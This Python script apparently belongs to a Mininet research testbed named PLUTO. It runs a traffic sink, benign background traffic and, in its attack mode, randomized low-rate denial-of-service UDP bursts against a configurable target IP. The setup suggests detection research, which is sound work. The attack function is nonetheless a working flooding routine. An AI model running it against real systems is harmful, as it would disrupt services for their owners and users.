#!/usr/bin/env python3
"""
Script 2: PLUTO Real-Time Traffic Generator
=============================================
Orchestrates both normal benign traffic and LDoS attack bursts in real time
across Mininet hosts.

Modes:
  1. --mode server : Runs on victim (h1) to receive incoming traffic (via iperf server).
  2. --mode normal : Runs on benign hosts (h2, h3, h5) to generate realistic TCP/UDP
                     background traffic. Logs throughput to /tmp/iperf_h2.log.
  3. --mode attack : Runs on attacker host (h7) to generate randomized LDoS UDP bursts.
                     Dynamically randomizes T (0.5 - 2.5s) and L (0.05 - 0.5s) per burst.
                     Logs burst statistics to /tmp/attacker.log.

Usage:
    # Victim (h1):
    python traffic_generator.py --mode server --port 5001

    # Benign Host (h2):
    python traffic_generator.py --mode normal --target 10.0.0.1 --duration 300 --log /tmp/iperf_h2.log

    # Attacker Host (h7):
    python traffic_generator.py --mode attack --target 10.0.0.1 --duration 120 --flows 72 --log /tmp/attacker.log
"""

import argparse
import os
import random
import socket
import sys
import threading
import time
from benign_traffic import generate_discrete_traffic

VICTIM_IP         = "10.0.0.1"
ATTACK_FLOW_COUNT = 72
PKT_SZ            = 1400


def run_server(port: int):
    print(f"[*] Starting PLUTO Clean Traffic Sink on TCP/UDP port {port}...")
    stats = {"bytes": 0, "last_bytes": 0, "last_time": time.time()}

    def tcp_server():
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind(("0.0.0.0", port))
            s.listen(50)
            while True:
                conn, _ = s.accept()
                threading.Thread(target=handle_tcp, args=(conn,), daemon=True).start()
        except Exception:
            pass
        finally:
            s.close()

    def handle_tcp(conn):
        try:
            while True:
                data = conn.recv(8192)
                if not data:
                    break
                stats["bytes"] += len(data)
        except Exception:
            pass
        finally:
            conn.close()

    def udp_server():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind(("0.0.0.0", port))
            while True:
                data, _ = s.recvfrom(8192)
                stats["bytes"] += len(data)
        except Exception:
            pass
        finally:
            s.close()

    t1 = threading.Thread(target=tcp_server, daemon=True)
    t2 = threading.Thread(target=udp_server, daemon=True)
    t1.start()
    t2.start()

    print(f"[*] Traffic Sink actively receiving discrete web/API bursts on port {port}...")
    try:
        while True:
            time.sleep(3)
            now = time.time()
            dur = now - stats["last_time"]
            delta = stats["bytes"] - stats["last_bytes"]
            if delta > 0 and dur > 0:
                mbps = (delta * 8) / (dur * 1_000_000)
                tot_mb = stats["bytes"] / 1_000_000
                print(f"[SINK] Received: {tot_mb:.2f} MB total | Rate: {mbps:.2f} Mbits/sec")
                sys.stdout.flush()
            stats["last_bytes"] = stats["bytes"]
            stats["last_time"] = now
    except KeyboardInterrupt:
        print("\n[*] Traffic Sink stopped by user.")


def run_normal_traffic(target: str, port: int, duration: int, interval: int, log_path: str = None):
    print(f"[*] Generating Random & Discrete TCP/UDP Web Bursts -> {target}:{port} (Duration: {duration}s)")
    generate_discrete_traffic(target, port, duration, interval, log_path)


def run_attack_traffic(target: str, n_flows: int, duration: int, log_path: str = None):
    print(f"[*] Generating Randomized LDoS Attack Bursts -> {target} (Flows: {n_flows}, Max Duration: {duration}s)")

    out_file = None
    if log_path:
        log_dir = os.path.dirname(log_path)
        if log_dir and not os.path.exists(log_dir):
            os.makedirs(log_dir, exist_ok=True)
        try:
            if os.path.exists(log_path):
                os.remove(log_path)
        except OSError:
            pass
        out_file = open(log_path, "w", buffering=1)
        print(f"[*] Logging attack bursts to: {log_path}")

    ports = list(range(9000, 9000 + n_flows))
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    def log_print(msg):
        print(msg)
        sys.stdout.flush()
        if out_file:
            out_file.write(msg + "\n")
            out_file.flush()

    log_print(f"[ATTACKER] LDoS: Generating RANDOMIZED bursts -> {target}")
    burst_n = 0
    start_time = time.time()

    try:
        while True:
            if duration > 0 and (time.time() - start_time) >= duration:
                log_print(f"[ATTACKER] Reached specified duration ({duration}s). Stopping.")
                break

            # Randomize T (attack period) and L (burst duration) dynamically
            t_val = round(random.uniform(0.5, 2.5), 2)
            l_val = round(random.uniform(0.05, 0.5), 2)

            t0 = time.time()
            cnt = 0
            while time.time() - t0 < l_val:
                try:
                    sock.sendto(b"\x00" * PKT_SZ, (target, random.choice(ports)))
                    cnt += 1
                except Exception:
                    pass

            burst_n += 1
            dur = time.time() - t0
            log_print(f"[ATTACKER] Burst #{burst_n}: {cnt} pkts in {dur:.3f}s (T={t_val}s, L={l_val}s)")

            gap = t_val - dur
            if gap > 0:
                time.sleep(gap)
    except KeyboardInterrupt:
        log_print("[ATTACKER] Interrupted by user.")
    finally:
        sock.close()
        log_print("[ATTACKER] Stopped")
        if out_file:
            out_file.close()


def main():
    parser = argparse.ArgumentParser(description="Script 2: PLUTO Real-Time Traffic Generator")
    parser.add_argument("--mode",     choices=["server", "normal", "attack"], required=True, help="Traffic generation mode")
    parser.add_argument("--target",   default=VICTIM_IP, help="Target IP address (default: 10.0.0.1)")
    parser.add_argument("--port",     type=int, default=5001, help="Target port for server/normal traffic (default: 5001)")
    parser.add_argument("--duration", type=int, default=60, help="Duration in seconds (default: 60)")
    parser.add_argument("--interval", type=int, default=3, help="Throughput reporting interval in seconds (default: 3)")
    parser.add_argument("--flows",    type=int, default=ATTACK_FLOW_COUNT, help="Number of simulated attacker flows (default: 72)")
    parser.add_argument("--log",      default=None, help="Optional log file path (/tmp/iperf_h2.log or /tmp/attacker.log)")
    args = parser.parse_args()

    if args.mode == "server":
        run_server(args.port)
    elif args.mode == "normal":
        run_normal_traffic(args.target, args.port, args.duration, args.interval, args.log)
    elif args.mode == "attack":
        run_attack_traffic(args.target, args.flows, args.duration, args.log)


if __name__ == "__main__":
    main()
